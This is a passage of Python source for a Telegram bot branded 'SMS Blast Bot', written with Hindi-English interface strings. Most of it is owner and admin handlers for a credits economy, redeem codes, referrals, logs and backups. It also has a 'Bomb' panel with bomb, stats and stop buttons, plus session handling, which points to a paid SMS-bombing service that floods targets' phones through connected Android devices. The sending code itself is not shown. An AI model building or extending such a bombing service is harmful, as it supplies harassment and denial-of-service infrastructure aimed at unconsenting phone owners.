    def _remove(d):
        codes = d.get("redeem_codes", {})
        if code not in codes:
            return None
        cdata = codes[code]
        used_by = list(cdata.get("used_by", []))
        credits_per_user = cdata.get("credits", 0)
        affected = []
        for uid in used_by:
            k = str(uid)
            if k in d.get("users", {}):
                current = d["users"][k].get("credits", 0)
                new_val = max(0, current - credits_per_user)
                deducted = current - new_val
                d["users"][k]["credits"] = new_val
                if deducted > 0:
                    affected.append((uid, deducted, new_val))
        # clear the used_by list + reset uses_left so code can be reused cleanly if desired
        cdata["used_by"] = []
        return {"affected": affected, "credits_per_user": credits_per_user}

    result = atomic_update(_remove)

    if result is None:
        await safe_edit(cq.message, 
            f"{em(EMOJI_CROSS, '❌')} Code nahi mila ya already processed!",
            reply_markup=kb([(f"{sc('back')}", "owner:redeem:menu")]),
            parse_mode="HTML"
        )
        return

    affected = result["affected"]

    notified = 0
    for uid, deducted, new_val in affected:
        try:
            await cq.bot.send_message(
                uid,
                f"{em(EMOJI_WARNING, '⚠️')} <b>Credits Adjusted</b>\n\n"
                f"Redeem code <code>{code}</code> se mile <b>{deducted}</b> credits wapas le liye gaye hain.\n"
                f"{em(EMOJI_MONEY, '💳')} New Balance: <b>{new_val}</b>",
                parse_mode="HTML"
            )
            notified += 1
        except:
            pass
        await asyncio.sleep(0.05)

    await safe_edit(cq.message, 
        f"{em(EMOJI_CHECK, '✅')} <b>Credits Removed!</b>\n\n"
        f"{em(EMOJI_GIFT, '🎁')} Code: <code>{code}</code>\n"
        f"{em(EMOJI_STAR, '👥')} Users Affected: <b>{len(affected)}</b>\n"
        f"{em(EMOJI_BELL, '📨')} Notified: <b>{notified}</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:redeem:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:credits:add")
async def owner_credits_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_credits_uid)
    await safe_edit(cq.message, 
        f"{em(EMOJI_MONEY, '💰')} <b>Add Credits</b>\n\n{sc('step 1/2')}: User ka Telegram ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.add_credits_uid)
async def owner_credits_add_uid(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    try:
        uid = int(msg.text.strip())
        await state.update_data(credit_uid=uid)
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    await state.set_state(S.add_credits_amount)
    await msg.answer(
        f"{em(EMOJI_MONEY, '💰')} <b>{sc('step 2/2')}</b>\n\nKitne credits add karne hain?",
        reply_markup=kb([(f"{sc('cancel')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.add_credits_amount)
async def owner_credits_add_amount(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        amount = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid number bhejo.", parse_mode="HTML")
        return

    fsmd = await state.get_data()
    uid = fsmd.get("credit_uid")

    def _add(d):
        add_credits(uid, amount, d, is_manual=True)
        return get_user_credits(uid, d)

    new_balance = atomic_update(_add)
    await state.clear()

    try:
        await msg.bot.send_message(
            uid,
            f"{em(EMOJI_MONEY, '💰')} <b>Credits Added!</b>\n\n+{amount} credits mile hain!\n{em(EMOJI_MONEY, '💳')} Balance: <b>{new_balance}</b>",
            parse_mode="HTML"
        )
    except: pass

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>{amount} credits</b> added to <code>{uid}</code>!\n{em(EMOJI_MONEY, '💳')} New Balance: <b>{new_balance}</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:credits:deduct")
async def owner_credits_deduct_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.deduct_credits_uid)
    await safe_edit(cq.message, 
        f"{em(EMOJI_MONEY, '💰')} <b>Deduct Credits</b>\n\n{sc('step 1/2')}: User ka Telegram ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.deduct_credits_uid)
async def owner_credits_deduct_uid(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    try:
        uid = int(msg.text.strip())
        await state.update_data(deduct_uid=uid)
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    await state.set_state(S.deduct_credits_amount)
    await msg.answer(
        f"{em(EMOJI_MONEY, '💰')} <b>{sc('step 2/2')}</b>\n\nKitne credits deduct karne hain?",
        reply_markup=kb([(f"{sc('cancel')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.message(S.deduct_credits_amount)
async def owner_credits_deduct_amount(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        amount = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid number bhejo.", parse_mode="HTML")
        return

    fsmd = await state.get_data()
    uid = fsmd.get("deduct_uid")
    success = deduct_credits(uid, amount, d)
    save(d)
    await state.clear()

    if success:
        try:
            await msg.bot.send_message(
                uid,
                f"{em(EMOJI_WARNING, '⚠️')} <b>Credits Deducted!</b>\n\n-{amount} credits kat gaye.\n{em(EMOJI_MONEY, '💳')} Balance: <b>{get_user_credits(uid, d)}</b>",
                parse_mode="HTML"
            )
        except: pass
        await msg.answer(
            f"{em(EMOJI_CHECK, '✅')} <b>{amount} credits</b> deducted from <code>{uid}</code>!\n{em(EMOJI_MONEY, '💳')} New Balance: <b>{get_user_credits(uid, d)}</b>",
            reply_markup=kb([(f"{sc('back')}", "owner:home")]),
            parse_mode="HTML"
        )
    else:
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Insufficient credits! User ke paas sirf <b>{get_user_credits(uid, d)}</b> credits hain.",
            reply_markup=kb([(f"{sc('back')}", "owner:home")]),
            parse_mode="HTML"
        )

@R.callback_query(F.data == "owner:settings")
async def owner_settings(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    settings = d.get("settings", {})

    text = (
        f"{em(EMOJI_GEAR, '⚙️')} <b>Bot Settings</b>\n\n"
        f"{em(EMOJI_GIFT, '🎁')} Referral Credits: <b>{settings.get('ref_credits', 3)}</b>\n"
        f"{em(EMOJI_CROWN, '👑')} Max Owners: <b>{settings.get('max_owners', 6)}</b>\n\n"
        f"<i>Settings change karne ke liye niche se select karein.</i>"
    )
    rows = [
        [btn("sᴇᴛ ʀᴇғᴇʀʀᴀʟ ᴄʀᴇᴅɪᴛs", "owner:settings:ref", EMOJI_GIFT, "🎁")],
        [btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")]
    ]
    await safe_edit(cq.message, text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "owner:settings:ref")
async def owner_settings_ref(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.set_ref_credits)
    await safe_edit(cq.message, 
        f"{em(EMOJI_GIFT, '🎁')} <b>Set Referral Credits</b>\n\nReferral pe kitne credits dena hai?\n<i>Example: 5</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:settings")]),
        parse_mode="HTML"
    )

@R.message(S.set_ref_credits)
async def owner_settings_ref_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        credits = int(msg.text.strip())
        if credits < 0: raise ValueError
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid positive number bhejo.", parse_mode="HTML")
        return

    d.setdefault("settings", {})["ref_credits"] = credits
    d["premium"]["ref_credits"] = credits
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Referral Credits Updated!</b>\n\nAb har referral pe <b>{credits}</b> credits milenge.",
        reply_markup=kb([(f"{sc('back')}", "owner:settings")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:activity")
async def owner_activity_log(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return

    log_entries = d.get("activity_log", [])[-20:]
    if not log_entries:
        text = f"{em(EMOJI_GEAR, '📜')} <b>Activity Log</b>\n\n<i>Koi activity nahi hai abhi tak.</i>"
    else:
        lines = [f"{em(EMOJI_GEAR, '📜')} <b>Recent Activity Log</b>\n"]
        for entry in reversed(log_entries):
            ts = fmt_time(entry.get("timestamp", 0))
            action = entry.get("action", "unknown")
            uid = entry.get("uid", 0)
            details = entry.get("details", "")
            lines.append(f"[{ts}] <code>{uid}</code> — <b>{action}</b> — {details}")
        text = "\n".join(lines)

    await safe_edit(cq.message, 
        text,
        reply_markup=kb([
            (f"{sc('refresh')}", "owner:activity"),
            (f"{sc('back')}", "owner:home")
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:sms_history")
async def owner_sms_history(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return

    all_history = d.get("sms_history", {})
    total_entries = sum(len(v) for v in all_history.values())

    text = f"{em(EMOJI_STAR, '📋')} <b>Global SMS History</b>\n\nTotal Records: <b>{total_entries}</b>\n\n"
    text += "<i>Per-user history unke Stats mein available hai.</i>"

    await safe_edit(cq.message, 
        text,
        reply_markup=kb([(f"{sc('back')}", "owner:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data.in_({"user:home", "user:cancel"}))
async def user_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    uid = cq.from_user.id

    joined, missing = await user_joined_all(cq.bot, uid, d)
    if not joined:
        await safe_edit(cq.message, force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if is_owner(uid, d):
        await safe_edit(cq.message, owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
        return
    if is_admin(uid, d):
        await safe_edit(cq.message, admin_panel_text(d), reply_markup=admin_kb(d), parse_mode="HTML")
        return
    if not can_use(uid, d):
        await safe_edit(cq.message, f"{em(EMOJI_CROSS, '⛔')} Access nahi hai!", parse_mode="HTML")
        return
    await safe_edit(cq.message, user_home_text(uid, d), reply_markup=user_kb(), parse_mode="HTML")

@R.callback_query(F.data == "user:credits")
async def user_credits(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    credits = get_user_credits(uid, d)
    await cq.answer(f"💰 Credits: {credits}\nOwner: {SUPER_ADMIN_NAME}", show_alert=True)

def do_redeem_code(uid: int, code: str):
    """
    Atomically validate + consume a redeem code.
    Returns (status, credits) where status in:
      'ok', 'invalid', 'expired', 'used'
    """
    code = code.strip().upper()

    def _redeem(d):
        codes = d.get("redeem_codes", {})
        if code not in codes:
            return ("invalid", 0)
        code_data = codes[code]
        if code_data.get("uses_left", 0) <= 0:
            return ("expired", 0)
        if uid in code_data.get("used_by", []):
            return ("used", 0)

        credits = code_data["credits"]
        add_credits(uid, credits, d, is_manual=False)
        code_data["uses_left"] = code_data.get("uses_left", 1) - 1
        code_data.setdefault("used_by", []).append(uid)
        return ("ok", credits)

    return atomic_update(_redeem)

@R.callback_query(F.data == "user:redeem")
async def user_redeem_start(cq: CallbackQuery, state: FSMContext):
    await state.set_state(S.redeem_code)
    await safe_edit(cq.message, 
        f"{em(EMOJI_GIFT, '🎁')} <b>Redeem Code</b>\n\nApna redeem code enter karein:\n<i>Example: GIFTABC123</i>",
        reply_markup=kb([(f"{sc('cancel')}", "user:home")]),
        parse_mode="HTML"
    )

@R.message(S.redeem_code)
async def user_redeem_done(msg: Message, state: FSMContext):
    uid = msg.from_user.id
    code = msg.text.strip()
    await state.clear()

    status, credits = do_redeem_code(uid, code)

    if status == "invalid":
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid redeem code!", reply_markup=kb([(f"{sc('home')}", "user:home")]), parse_mode="HTML")
        return
    if status == "expired":
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Ye code expire ho gaya hai!", reply_markup=kb([(f"{sc('home')}", "user:home")]), parse_mode="HTML")
        return
    if status == "used":
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Aap pehle se ye code use kar chuke hain!", reply_markup=kb([(f"{sc('home')}", "user:home")]), parse_mode="HTML")
        return

    d = load()
    await msg.answer(
        f"{em(EMOJI_GIFT, '🎉')} <b>Redeem Successful!</b>\n\n{em(EMOJI_MONEY, '💰')} +{credits} credits added!\n{em(EMOJI_MONEY, '💳')} Balance: <b>{get_user_credits(uid, d)}</b>",
        reply_markup=kb([(f"{sc('home')}", "user:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "user:refer")
async def user_refer(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    code = generate_user_refer_code(uid, d)
    save(d)
    ref_credits = d.get("settings", {}).get("ref_credits", 3)

    me = await cq.bot.get_me()
    await safe_edit(cq.message, 
        f"{em(EMOJI_STAR, '👥')} <b>Referral Program</b>\n\n"
        f"Apna referral code share karein aur har successful referral pe <b>{ref_credits}</b> credits paayein!\n\n"
        f"{em(EMOJI_GIFT, '🎁')} Your Code: <code>{code}</code>\n\n"
        f"{em(EMOJI_GEAR, '🔗')} Share Link:\n"
        f"https://t.me/{me.username}?start={code}",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "user:stats")
async def user_stats(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    udata = d["users"].get(str(uid), {})
    stats = d.get("stats", {})

    await safe_edit(cq.message, 
        f"{em(EMOJI_STAR, '📊')} <b>Your Stats</b>\n\n"
        f"{em(EMOJI_MONEY, '💰')} Credits: <b>{udata.get('credits', 0)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} SMS Sent: <b>{udata.get('uses', 0)}</b>\n"
        f"{em(EMOJI_GEAR, '📅')} Joined: <b>{fmt_time(udata.get('joined_at', 0))}</b>\n\n"
        f"{em(EMOJI_STAR, '📈')} Bot Total Sent: <b>{stats.get('total_sent', 0)}</b>",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "user:sms_history")
async def user_sms_history_legacy(cq: CallbackQuery, state: FSMContext):
    # redirect to paginated handler at page 0 without mutating frozen cq.data
    uid = cq.from_user.id
    d = load()
    hist = d.get("sms_history", {}).get(str(uid), [])
    per = 5
    page = 0
    total = len(hist)
    total_pages = max(1, (total + per - 1) // per)
    chunk = hist[-(page+1)*per:][:per][::-1] if hist else []
    lines = [f"{em(EMOJI_LIGHTNING,'📜')} <b>{bf('SMS HISTORY')}</b>\n{SEP_THIN}"]
    if not chunk:
        lines.append(f"<i>ᴋᴏɪ ʜɪsᴛᴏʀʏ ɴᴀʜɪɴ ᴍɪʟɪ.</i>")
    for h in chunk:
        ts  = fmt_time(h.get("timestamp", 0))
        num = mask_number(h.get("number", "?"))
        st  = h.get("status", "?")
        icon = em(EMOJI_CHECK,"✅") if st == "sent" else em(EMOJI_CROSS,"❌")
        lines.append(f"{icon} <code>{num}</code> — {ts}\n   <i>{h.get('message','')[:40]}</i>")
    nav = []
    if page < total_pages - 1:
        nav.append(btn("ɴᴇxᴛ ▶️", f"user:sms_history:{page+1}", EMOJI_GEAR,"▶️","primary"))
    rows = [nav] if nav else []
    rows.append([btn("🔙 ʙᴀᴄᴋ","user:home",EMOJI_GEAR,"🔙","primary")])
    await safe_edit(cq.message, Q("\n".join(lines)),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

# user:pricing handled below by user_pricing_view (Feature 7)

@R.callback_query(F.data == "user:info")
async def user_info(cq: CallbackQuery, state: FSMContext):
    await safe_edit(cq.message, 
        f"{em(EMOJI_GEAR, 'ℹ️')} <b>SMS Blast Bot {_VERSION}</b>\n\n"
        f"{em(EMOJI_GEAR, '🤖')} Bot for sending bulk SMS via Firebase-connected Android devices.\n\n"
        f"{em(EMOJI_CROWN, '👤')} Developer: <a href='{SUPER_ADMIN_LINK}'>{SUPER_ADMIN_NAME}</a>\n"
        f"{em(EMOJI_BELL, '💬')} Support: Contact owner ({SUPER_ADMIN_NAME}) for any issues.\n\n"
        f"<i>Bot use karne ke liye credits chahiye. Referral se free credits paayein!</i>",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML",
        disable_web_page_preview=True
    )

@R.callback_query(F.data == "noop")
async def noop(cq: CallbackQuery):
    await cq.answer()


@R.message(Command("logs"))
async def cmd_logs(msg: Message, state: FSMContext):
    """
    Compact export — only:
      1. Users who are currently members of the required Force-Join channels
      2. Users who received manually-added credits (via /addcredit or owner:credits:add)
    Kept small and quick to generate/read (no full DB dump).
    """
    await state.clear()
    uid = msg.from_user.id
    d = load()
    if not is_owner(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Owner only!", parse_mode="HTML")
        return

    wait = await msg.answer(f"{em(EMOJI_GEAR, '⏳')} Generating compact log...", parse_mode="HTML")

    log_lines = []
    log_lines.append("=" * 60)
    log_lines.append("  SMS BLAST BOT - COMPACT LOG EXPORT")
    log_lines.append(f"  Exported by: {uid} | Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    log_lines.append("=" * 60)
    log_lines.append("")

    users = d.get("users", {})

    # ── Section 1: Force-Join channel members ──────────────────
    fj = d.get("force_join", {})
    channels = fj.get("channels", [])
    log_lines.append("[FORCE JOIN CHANNELS]")
    log_lines.append(f"Enabled: {fj.get('enabled', False)} | Channels: {len(channels)}")
    for ch in channels:
        log_lines.append(f"  - {ch.get('title', 'Channel')} (ID: {ch.get('id')})")
    log_lines.append("")

    fj_member_lines = []
    if fj.get("enabled") and channels:
        checked = 0
        for uid_str in users:
            try:
                target_uid = int(uid_str)
            except ValueError:
                continue
            is_member_of_all = True
            joined_channels = []
            for ch in channels:
                if not ch.get("required", True):
                    continue
                ok = await check_membership(msg.bot, target_uid, ch["id"])
                if ok:
                    joined_channels.append(ch.get("title", "Channel"))
                else:
                    is_member_of_all = False
            if joined_channels:
                udata = users[uid_str]
                fj_member_lines.append(
                    f"  UID: {uid_str} | Name: {udata.get('name', 'Unknown')} | "
                    f"Joined: {', '.join(joined_channels)}{' (ALL)' if is_member_of_all else ' (PARTIAL)'}"
                )
            checked += 1
            if checked % 20 == 0:
                await asyncio.sleep(0.5)   # throttle to stay under Telegram's rate limits

    log_lines.append(f"[FORCE JOIN MEMBERS] Total: {len(fj_member_lines)}")
    log_lines.extend(fj_member_lines if fj_member_lines else ["  (none)"])
    log_lines.append("")

    # ── Section 2: Manually credited users ──────────────────────
    manual_lines = []
    for uid_str, udata in users.items():
        manual_amt = udata.get("manual_added_credits", 0)
        if manual_amt and manual_amt > 0:
            manual_lines.append(
                f"  UID: {uid_str} | Name: {udata.get('name', 'Unknown')} | "
                f"Manual Credits: {manual_amt} | Current Balance: {udata.get('credits', 0)}"
            )

    log_lines.append(f"[MANUALLY CREDITED USERS] Total: {len(manual_lines)}")
    log_lines.extend(manual_lines if manual_lines else ["  (none)"])
    log_lines.append("")

    log_lines.append("=" * 60)
    log_lines.append("  END OF COMPACT LOG")
    log_lines.append("=" * 60)

    log_text = "\n".join(log_lines)

    from aiogram.types import BufferedInputFile
    file_bytes = io.BytesIO(log_text.encode("utf-8"))
    file_bytes.name = f"compact_logs_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

    try:
        await wait.delete()
    except Exception:
        pass

    await msg.answer_document(
        document=BufferedInputFile(file_bytes.getvalue(), filename=file_bytes.name),
        caption=(
              f"{em(EMOJI_GEAR, '📜')} <b>Compact Log Export</b>\n"
              f"{em(EMOJI_CHECK, '✅')} Force-Join Members: <b>{len(fj_member_lines)}</b>\n"
              f"{em(EMOJI_MONEY, '💰')} Manually Credited: <b>{len(manual_lines)}</b>\n"
              f"{em(EMOJI_GEAR, '📅')} Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        ),
        parse_mode="HTML"
    )



@R.message(F.text == sc("💣 Bomb"))
async def reply_kb_bomb(msg: Message, state: FSMContext):
    await state.clear(); d=load(); uid=msg.from_user.id
    if not can_use(uid,d):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ɴᴏ ᴀᴄᴄᴇss"),parse_mode="HTML"); return
    creds=get_user_credits(uid,d)
    body=(f"{em(EMOJI_BOMB,'💣')} <b>{bf('BOMB PANEL')}</b>\n{SEP}\n"
          f"{em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs: <b>{creds}</b>\n{SEP}")
    await msg.answer(Q(body),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("💣 ʙᴏᴍʙ ɴᴏᴡ","bomb:enter_num",EMOJI_BOMB,"💣","danger"),
             btn("📊 sᴛᴀᴛs","bomb:stats",EMOJI_CHART,"📊","primary")],
            [btn("🛑 sᴛᴏᴘ","bomb:stop",EMOJI_CROSS,"🛑","danger")],
        ]),parse_mode="HTML")

# ══════════════════════════════════════════════════════════════════
# MISSING HANDLERS — all new tab-5 buttons + stopall + backup etc.
# ══════════════════════════════════════════════════════════════════

# owner:stopall — cancel every active blast session
@R.callback_query(F.data == "owner:stopall")
async def owner_stopall(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    stopped = 0
    for uid, sess in list(USER_SESSIONS.items()):
        if sess.task and not sess.task.done():
            sess.cancelled = True
            sess.task.cancel()
            stopped += 1
    for uid, bs in list(_BOMB_SESSIONS.items()):
        bs.cancelled = True
        if bs.task: bs.task.cancel()
        _BOMB_SESSIONS.pop(uid, None)
        stopped += 1
    await cq.answer(f"🛑 {stopped} sessions stopped!", show_alert=True)
    d = load()
    await safe_edit(cq.message, owner_panel_text(d, 1),
                    reply_markup=owner_kb(d, 1), parse_mode="HTML")

# owner:backup — open backup manager panel
@R.callback_query(F.data == "owner:backup")
async def owner_backup_now(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    d   = load()
    cur = d.get("settings", {}).get("backup_interval", _DEFAULT_BACKUP_INTERVAL)
    body = Q(
        f"📦 <b>{bf('BACKUP MANAGER')}</b>\n{SEP_THIN}\n"
        f"⏱ ᴀᴜᴛᴏ ɪɴᴛᴇʀᴠᴀʟ   : <b>{cur}</b>\n"
        f"📊 ᴛᴏᴛᴀʟ ʙᴀᴄᴋᴜᴘs    : <b>{_backup_count}</b>\n"
        f"🕐 ʟᴀsᴛ ʙᴀᴄᴋᴜᴘ     : "
        f"<b>{'Never' if not _last_backup_ts else fmt_time(_last_backup_ts)}</b>\n"
        f"{SEP_THIN}\n"
        f"<i>ʙᴀᴄᴋᴜᴘ ʟᴏɢ ᴄʜᴀɴɴᴇʟ ᴘᴇ ᴊᴀᴛᴀ ʜᴀɪ.</i>"
    )
    await safe_edit(
        cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("📦 ʙᴀᴄᴋᴜᴘ ᴀʙʜɪ",    "owner:backup:now",      EMOJI_CRYSTAL, "📦", "success"),
             btn("⏱ ɪɴᴛᴇʀᴠᴀʟ sᴇᴛ",   "owner:backup:settings", EMOJI_GEAR,    "⏱", "primary")],
            [btn("🔙 ʙᴀᴄᴋ",             "owner:tab:3",           EMOJI_GEAR,    "🔙", "primary")],
        ]),
        parse_mode="HTML"
    )

# owner:backup:now — immediate backup send
@R.callback_query(F.data == "owner:backup:now")
async def owner_backup_send_now(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    await cq.answer("📦 Sending...", show_alert=False)
    ok = await _do_backup(cq.bot)
    if ok:
        await cq.answer("✅ Backup sent to log channel!", show_alert=True)
    else:
        await cq.answer("❌ Backup failed! Check logs.", show_alert=True)

# owner:backup:settings — configure backup interval
@R.callback_query(F.data == "owner:backup:settings")
async def owner_backup_settings(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    d   = load()
    cur = d.get("settings", {}).get("backup_interval", _DEFAULT_BACKUP_INTERVAL)
    body = Q(
        f"📦 <b>{bf('AUTO BACKUP SETTINGS')}</b>\n{SEP_THIN}\n"
        f"⏱ ᴄᴜʀʀᴇɴᴛ ɪɴᴛᴇʀᴠᴀʟ : <b>{cur}</b>\n"
        f"📊 ᴛᴏᴛᴀʟ ʙᴀᴄᴋᴜᴘs    : <b>{_backup_count}</b>\n"
        f"🕐 ʟᴀsᴛ ʙᴀᴄᴋᴜᴘ     : "
        f"<b>{'Never' if not _last_backup_ts else fmt_time(_last_backup_ts)}</b>\n"
        f"{SEP_THIN}\nɪɴᴛᴇʀᴠᴀʟ sᴇʟᴇᴄᴛ ᴋᴀʀᴏ:"
    )
    rows = []
    for k in _BACKUP_INTERVALS:
        style = "success" if k == cur else "primary"
        rows.append([btn(f"{'✅ ' if k==cur else ''}{k}", f"owner:backup:set:{k}",
                         EMOJI_GEAR, "⏱", style)])
    rows.append([
        btn("📦 ʙᴀᴄᴋᴜᴘ ɴᴏᴡ", "owner:backup",         EMOJI_CRYSTAL, "📦", "success"),
        btn("🔙 ʙᴀᴄᴋ",         "owner:tab:3",          EMOJI_GEAR,    "🔙", "primary"),
    ])
    await safe_edit(cq.message, body,
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                    parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:backup:set:"))
async def owner_backup_set_interval(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    key = cq.data.split(":")[-1]
    if key not in _BACKUP_INTERVALS:
        await cq.answer("❌ Invalid interval!", show_alert=True); return
    def _set(d):
        d.setdefault("settings", {})["backup_interval"] = key
    atomic_update(_set)
    await cq.answer(f"✅ Backup interval set to {key}!", show_alert=True)
    # re-show settings
    d   = load()
    body = Q(
        f"📦 <b>{bf('AUTO BACKUP SETTINGS')}</b>\n{SEP_THIN}\n"
        f"⏱ ᴄᴜʀʀᴇɴᴛ ɪɴᴛᴇʀᴠᴀʟ : <b>{key}</b>\n"
        f"📊 ᴛᴏᴛᴀʟ ʙᴀᴄᴋᴜᴘs    : <b>{_backup_count}</b>\n"
        f"🕐 ʟᴀsᴛ ʙᴀᴄᴋᴜᴘ     : "
        f"<b>{'Never' if not _last_backup_ts else fmt_time(_last_backup_ts)}</b>\n"
        f"{SEP_THIN}\n✅ ɪɴᴛᴇʀᴠᴀʟ ᴜᴘᴅᴀᴛᴇᴅ!"
    )
    rows = []
    for k in _BACKUP_INTERVALS:
        style = "success" if k == key else "primary"
        rows.append([btn(f"{'✅ ' if k==key else ''}{k}", f"owner:backup:set:{k}",
                         EMOJI_GEAR, "⏱", style)])
    rows.append([
        btn("📦 ʙᴀᴄᴋᴜᴘ ɴᴏᴡ", "owner:backup",  EMOJI_CRYSTAL, "📦", "success"),
        btn("🔙 ʙᴀᴄᴋ",         "owner:tab:3",  EMOJI_GEAR,    "🔙", "primary"),
    ])
    await safe_edit(cq.message, body,
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                    parse_mode="HTML")

# owner:credits:all — view credits of ALL users
@R.callback_query(F.data == "owner:credits:all")
async def owner_credits_all(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    d = load()
    users = d.get("users", {})
    items = sorted(users.items(), key=lambda x: x[1].get("credits", 0), reverse=True)
    lines = [f"{em(EMOJI_COIN,'💰')} <b>{bf('ALL USER CREDITS')}</b>\n{SEP_THIN}"]
    total = 0
    for uid_str, udata in items[:30]:
        c = udata.get("credits", 0)
        total += c
        name = udata.get("name", "?")[:14]
        lines.append(f"<code>{uid_str}</code> — {name} : <b>{c}</b>")
    if len(items) > 30:
        lines.append(f"<i>...+{len(items)-30} more users</i>")
    lines.append(f"{SEP_THIN}\n{em(EMOJI_COIN,'💰')} ᴛᴏᴛᴀʟ ᴄʀᴇᴅɪᴛs ɪɴ sʏsᴛᴇᴍ: <b>{total}</b>")
    await safe_edit(
        cq.message, Q("\n".join(lines)),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔙 ʙᴀᴄᴋ", "owner:tab:2", EMOJI_GEAR, "🔙", "primary")]
        ]),
        parse_mode="HTML"
    )

# owner:devices — show live firebase device list
@R.callback_query(F.data == "owner:devices")
async def owner_devices(cq: CallbackQuery):
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    devices = get_cached_devices()
    if not devices:
        body = (f"{em(EMOJI_PHONE,'📡')} <b>{bf('DEVICES')}</b>\n{SEP_THIN}\n"
                f"{em(EMOJI_CROSS,'🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs ᴏɴʟɪɴᴇ\n"
